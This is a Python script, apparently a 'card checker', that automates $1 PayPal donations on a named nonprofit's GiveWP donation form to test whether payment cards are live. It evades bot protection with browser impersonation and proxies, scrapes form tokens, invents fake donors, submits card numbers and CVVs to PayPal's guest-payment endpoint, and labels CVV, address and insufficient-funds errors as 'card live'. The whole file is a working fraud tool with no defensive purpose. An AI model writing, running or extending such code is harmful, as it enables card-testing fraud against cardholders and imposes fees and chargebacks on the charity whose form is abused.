#!/usr/bin/env python3
"""
paypal_checker.py — PayPal $1 donation (awwatersheds.org GiveWP flow).
Uses curl_cffi if available (bypasses Cloudflare).
"""
import re
import json
import random
import time

try:
    from curl_cffi import requests as cffi_requests
    HAS_CFFI = True
except ImportError:
    HAS_CFFI = False
    import requests as cffi_requests

try:
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except Exception:
    pass


SITE = "https://awwatersheds.org"
DONATE_URL = SITE + "/donate/"
AJAX_URL = SITE + "/wp-admin/admin-ajax.php"
PAYPAL_GRAPHQL = "https://www.paypal.com/graphql?approveGuestPaymentWithCreditCard"
AMOUNT = "1.00"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

FIRST_NAMES = ["James", "Mary", "Robert", "Patricia", "John", "Jennifer",
               "Michael", "Linda", "William", "Elizabeth", "David", "Barbara"]
LAST_NAMES = ["Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia",
              "Miller", "Davis", "Rodriguez", "Martinez", "Wilson", "Thomas"]
ADDRESSES = [
    {"line1": "742 Evergreen Terrace", "city": "Springfield", "state": "IL", "zip": "62704"},
    {"line1": "123 Maple Street", "city": "Anytown", "state": "NY", "zip": "10001"},
    {"line1": "456 Oak Avenue", "city": "Riverside", "state": "CA", "zip": "92501"},
    {"line1": "321 Elm Boulevard", "city": "Portland", "state": "OR", "zip": "97201"},
    {"line1": "654 Cedar Lane", "city": "Austin", "state": "TX", "zip": "73301"},
]
PHONE_PREFIXES = ["212", "310", "312", "415", "602", "713", "206", "305"]
EMAIL_DOMAINS = ["gmail.com", "yahoo.com", "outlook.com", "protonmail.com"]


def _mask(card):
    s = re.sub(r"\D", "", (card or "").split("|")[0])
    if len(s) < 10:
        return "*" * len(s)
    return s[:6] + "*" * (len(s) - 10) + s[-4:]


def parse_card(raw):
    parts = re.split(r"[|:,]", raw.strip())
    if len(parts) < 4:
        raise ValueError("format: cc|mm|yy|cvv")
    n = parts[0].strip()
    m = parts[1].strip().zfill(2)
    y = parts[2].strip()
    c = parts[3].strip()
    if len(y) == 2:
        y = "20" + y
    if not re.sub(r"\D", "", n).isdigit() or len(re.sub(r"\D", "", n)) < 13:
        raise ValueError("invalid card number")
    return {"number": re.sub(r"\D", "", n), "mm": m, "yy": y, "cvc": c}


def random_donor():
    first = random.choice(FIRST_NAMES)
    last = random.choice(LAST_NAMES)
    addr = random.choice(ADDRESSES)
    phone = random.choice(PHONE_PREFIXES) + "".join(str(random.randint(0, 9)) for _ in range(7))
    email = f"{first.lower()}{random.randint(10, 9999)}@{random.choice(EMAIL_DOMAINS)}"
    return {"first": first, "last": last, "email": email, "phone": phone, "address": addr}


def detect_type(n):
    n = n.replace(" ", "")
    if n.startswith("4"): return "VISA"
    if re.match(r"^5[1-5]", n) or re.match(r"^2[2-7]", n): return "MASTER_CARD"
    if n.startswith(("34", "37")): return "AMEX"
    if n.startswith(("6011", "65")) or re.match(r"^64[4-9]", n): return "DISCOVER"
    return "VISA"


class PayPalEngine:
    def __init__(self, proxy=None):
        if HAS_CFFI:
            self.session = cffi_requests.Session(impersonate="chrome124")
        else:
            self.session = cffi_requests.Session()
        self.session.verify = False
        self.last_error = ""
        if proxy:
            if proxy.count(":") == 3 and "@" not in proxy:
                p = proxy.split(":")
                fmt = f"http://{p[2]}:{p[3]}@{p[0]}:{p[1]}"
                self.session.proxies = {"http": fmt, "https": fmt}
            elif "@" in proxy:
                self.session.proxies = {"http": f"http://{proxy}", "https": f"http://{proxy}"}
            else:
                self.session.proxies = {"http": f"http://{proxy}", "https": f"http://{proxy}"}
        self.ua = UA
        self.ajax_headers = {
            "User-Agent": self.ua,
            "Accept": "*/*",
            "Accept-Language": "en-US,en;q=0.9",
            "Origin": SITE,
            "Referer": DONATE_URL,
            "X-Requested-With": "XMLHttpRequest",
        }
        self.tokens = {}

    def scrape_tokens(self):
        try:
            r = self.session.get(DONATE_URL, headers={"User-Agent": self.ua}, timeout=20)
            html = r.text
            h = re.search(r'name="give-form-hash" value="(.*?)"', html)
            if not h:
                h = re.search(r'"base_hash":"(.*?)"', html)
            if not h:
                self.last_error = "hash not found (site blocked?)"
                return False
            self.tokens["hash"] = h.group(1)
            pfx = re.search(r'name="give-form-id-prefix" value="(.*?)"', html)
            fid = re.search(r'name="give-form-id" value="(.*?)"', html)
            if not pfx or not fid:
                self.last_error = "pfx/id not found"
                return False
            self.tokens["pfx"] = pfx.group(1)
            self.tokens["id"] = fid.group(1)
            return True
        except Exception as e:
            self.last_error = str(e)[:100]
            return False

    def register_donation(self, donor):
        data = {
            "give-honeypot": "",
            "give-form-id-prefix": self.tokens["pfx"],
            "give-form-id": self.tokens["id"],
            "give-form-title": "Sustainers Circle",
            "give-current-url": DONATE_URL,
            "give-form-url": DONATE_URL,
            "give-form-hash": self.tokens["hash"],
            "give-price-id": "custom",
            "give-amount": AMOUNT,
            "payment-mode": "paypal-commerce",
            "give_first": donor["first"],
            "give_last": donor["last"],
            "give_email": donor["email"],
            "give-lake-affiliation": "Other",
            "give_action": "purchase",
            "give-gateway": "paypal-commerce",
            "action": "give_process_donation",
            "give_ajax": "true",
        }
        try:
            r = self.session.post(AJAX_URL, headers=self.ajax_headers, data=data, timeout=20)
            return r.status_code == 200
        except Exception:
            return False

    def create_order(self, donor):
        data = {
            "give-honeypot": "",
            "give-form-id-prefix": self.tokens["pfx"],
            "give-form-id": self.tokens["id"],
            "give-form-title": "Sustainers Circle",
            "give-current-url": DONATE_URL,
            "give-form-url": DONATE_URL,
            "give-form-hash": self.tokens["hash"],
            "payment-mode": "paypal-commerce",
            "give-amount": AMOUNT,
            "give-gateway": "paypal-commerce",
            "give_first": donor["first"],
            "give_last": donor["last"],
            "give_email": donor["email"],
            "give-lake-affiliation": "Other",
            "give_action": "purchase",
            "action": "give_process_donation",
            "give_ajax": "true",
        }
        try:
            r = self.session.post(AJAX_URL, params={"action": "give_paypal_commerce_create_order"},
                                  headers=self.ajax_headers, data=data, timeout=20)
            text = (r.text or "").strip()
            if not text:
                self.last_error = "empty response"
                return None
            if text.startswith("<"):
                self.last_error = "HTML response (site blocked)"
                return None
            try:
                j = r.json()
            except ValueError:
                self.last_error = "invalid json response"
                return None
            if j.get("success") and "data" in j:
                return j["data"]["id"]
            self.last_error = j
            return None
        except Exception as e:
            self.last_error = str(e)[:150]
            return None

    def charge_card(self, order_id, card, donor):
        addr = donor["address"]
        graphql_h = {
            "Host": "www.paypal.com",
            "Paypal-Client-Context": order_id,
            "X-App-Name": "standardcardfields",
            "Paypal-Client-Metadata-Id": order_id,
            "User-Agent": self.ua,
            "Content-Type": "application/json",
            "Origin": "https://www.paypal.com",
            "Referer": f"https://www.paypal.com/smart/card-fields?token={order_id}",
            "X-Country": "US",
        }
        query = """
        mutation payWithCard(
            $token: String!, $card: CardInput, $paymentToken: String,
            $phoneNumber: String, $firstName: String, $lastName: String,
            $shippingAddress: AddressInput, $billingAddress: AddressInput,
            $email: String, $currencyConversionType: CheckoutCurrencyConversionType,
            $installmentTerm: Int, $identityDocument: IdentityDocumentInput,
            $feeReferenceId: String
        ) {
            approveGuestPaymentWithCreditCard(
                token: $token, card: $card, paymentToken: $paymentToken,
                phoneNumber: $phoneNumber, firstName: $firstName, lastName: $lastName,
                email: $email, shippingAddress: $shippingAddress,
                billingAddress: $billingAddress, currencyConversionType: $currencyConversionType,
                installmentTerm: $installmentTerm, identityDocument: $identityDocument,
                feeReferenceId: $feeReferenceId
            ) {
                flags { is3DSecureRequired }
                cart { intent cartId buyer { userId auth { accessToken } } returnUrl { href } }
                paymentContingencies {
                    threeDomainSecure { status method redirectUrl { href } parameter }
                }
            }
        }
        """
        billing = {
            "givenName": donor["first"], "familyName": donor["last"],
            "line1": addr["line1"], "line2": None,
            "city": addr["city"], "state": addr["state"],
            "postalCode": addr["zip"], "country": "US",
        }
        variables = {
            "token": order_id,
            "card": {
                "cardNumber": card["number"],
                "type": detect_type(card["number"]),
                "expirationDate": f"{card['mm']}/{card['yy']}",
                "postalCode": addr["zip"],
                "securityCode": card["cvc"],
            },
            "phoneNumber": donor["phone"],
            "firstName": donor["first"],
            "lastName": donor["last"],
            "email": donor["email"],
            "billingAddress": billing,
            "shippingAddress": billing,
            "currencyConversionType": "PAYPAL",
        }
        try:
            r = self.session.post(PAYPAL_GRAPHQL, headers=graphql_h,
                                  json={"query": query, "variables": variables},
                                  timeout=30)
            return r.text
        except Exception as e:
            return f"ERROR: {e}"

    def approve_order(self, order_id):
        data = {
            "give-honeypot": "",
            "give-form-id-prefix": self.tokens["pfx"],
            "give-form-id": self.tokens["id"],
            "give-form-hash": self.tokens["hash"],
            "payment-mode": "paypal-commerce",
            "give-amount": AMOUNT,
            "give-gateway": "paypal-commerce",
        }
        try:
            r = self.session.post(AJAX_URL,
                                  params={"action": "give_paypal_commerce_approve_order", "order": order_id},
                                  headers=self.ajax_headers, data=data, timeout=30)
            return r.text
        except Exception as e:
            return f"ERROR: {e}"


def analyze_response(paypal_text, approve_text=""):
    t = (paypal_text or "").upper()
    a = (approve_text or "").upper()

    if "APPROVESTATE\":\"APPROVED" in t:
        return "charged", "CHARGED", "APPROVED", "Payment approved — charged"
    if "PARENTTYPE\":\"AUTH" in t and "\"CARTID\"" in t:
        return "charged", "CHARGED", "AUTH_OK", "Auth successful — charged"
    if "\"APPROVEGUESTPAYMENTWITHCREDITCARD\"" in t and "\"ERRORS\"" not in t and "\"CARTID\"" in t:
        return "charged", "CHARGED", "SUCCESS", "Charged"

    if "CVV2_FAILURE" in t or "INVALID_SECURITY_CODE" in t:
        return "approved", "APPROVED", "CVV_ERROR", "CVV failure — card live"
    if "INVALID_BILLING_ADDRESS" in t:
        return "approved", "APPROVED", "AVS_FAILED", "AVS failed — card live"
    if "EXISTING_ACCOUNT_RESTRICTED" in t:
        return "approved", "APPROVED", "RESTRICTED", "Account restricted — live"
    if "INSUFFICIENT_FUNDS" in t:
        return "approved", "APPROVED", "INSUFFICIENT_FUNDS", "Insufficient funds — card live"
    if "3DSECUREREQUIRED" in t or "\"IS3DSECUREREQUIRED\":TRUE" in t:
        return "approved", "APPROVED", "3DS_REQUIRED", "3DS required — card live"

    declines = [
        ("DO_NOT_HONOR", "Do not honor"),
        ("ACCOUNT_CLOSED", "Account closed"),
        ("PAYER_ACCOUNT_LOCKED_OR_CLOSED", "Account locked/closed"),
        ("LOST_OR_STOLEN", "Lost/stolen"),
        ("SUSPECTED_FRAUD", "Suspected fraud"),
        ("INVALID_ACCOUNT", "Invalid account"),
        ("REATTEMPT_NOT_PERMITTED", "Reattempt not permitted"),
        ("ACCOUNT_BLOCKED_BY_ISSUER", "Blocked by issuer"),
        ("ORDER_NOT_APPROVED", "Order not approved"),
        ("PICKUP_CARD_SPECIAL_CONDITIONS", "Pickup card"),
        ("PAYER_CANNOT_PAY", "Payer cannot pay"),
        ("GENERIC_DECLINE", "Generic decline"),
        ("COMPLIANCE_VIOLATION", "Compliance violation"),
        ("TRANSACTION_NOT_PERMITTED", "Txn not permitted"),
        ("PAYMENT_DENIED", "Payment denied"),
        ("INVALID_TRANSACTION", "Invalid txn"),
        ("RESTRICTED_OR_INACTIVE_ACCOUNT", "Restricted/inactive"),
        ("SECURITY_VIOLATION", "Security violation"),
        ("EXPIRED_CARD", "Expired"),
        ("DECLINED_PLEASE_RETRY", "Declined - retry"),
        ("TX_ATTEMPTS_EXCEED_LIMIT", "Attempts exceeded"),
    ]
    combined = t + " " + a
    for kw, msg in declines:
        if kw in combined:
            return "declined", "DECLINED", kw[:30], msg

    try:
        j = json.loads(paypal_text)
        if "errors" in j:
            return "declined", "DECLINED", "API_ERROR", j["errors"][0].get("message", "unknown")[:120]
    except Exception:
        pass

    if paypal_text and paypal_text.startswith("ERROR:"):
        return "error", "ERROR", "NETWORK", paypal_text[:120]

    return "declined", "DECLINED", "UNKNOWN", "Unknown response"


def check(card, proxy=None):
    t0 = time.time()
    try:
        c = parse_card(card) if isinstance(card, str) else card
    except ValueError as e:
        return {"outcome": "error", "status": "ERROR", "code": "BAD_CARD",
                "message": str(e), "card": _mask(card if isinstance(card, str) else ""),
                "amount": "$1.00", "raw_response": {}, "elapsed": 0}

    donor = random_donor()
    engine = PayPalEngine(proxy=proxy)

    if not engine.scrape_tokens():
        return {"outcome": "error", "status": "ERROR", "code": "TOKEN_SCRAPE",
                "message": f"token scrape failed: {engine.last_error}",
                "card": _mask(card), "amount": "$1.00",
                "raw_response": {}, "elapsed": round(time.time() - t0, 2)}

    if not engine.register_donation(donor):
        return {"outcome": "error", "status": "ERROR", "code": "REGISTER_FAIL",
                "message": "donation registration failed",
                "card": _mask(card), "amount": "$1.00",
                "raw_response": {}, "elapsed": round(time.time() - t0, 2)}

    order_id = engine.create_order(donor)
    if not order_id:
        err = engine.last_error
        err_msg = ""
        if isinstance(err, dict):
            err_msg = str(err.get("data", {}).get("error", err))
        else:
            err_msg = str(err)
        return {"outcome": "declined", "status": "DECLINED", "code": "ORDER_FAIL",
                "message": err_msg[:120] or "PayPal order creation failed",
                "card": _mask(card), "amount": "$1.00",
                "raw_response": {"status": "DECLINED", "error": err_msg[:80]},
                "elapsed": round(time.time() - t0, 2)}

    paypal_resp = engine.charge_card(order_id, c, donor)
    approve_resp = engine.approve_order(order_id)

    outcome, status, code, msg = analyze_response(paypal_resp, approve_resp)

    return {
        "outcome": outcome,
        "status": status,
        "code": code,
        "message": msg[:100],
        "card": _mask(card),
        "amount": "$1.00",
        "raw_response": {"status": status, "message": msg[:80]},
        "elapsed": round(time.time() - t0, 2),
    }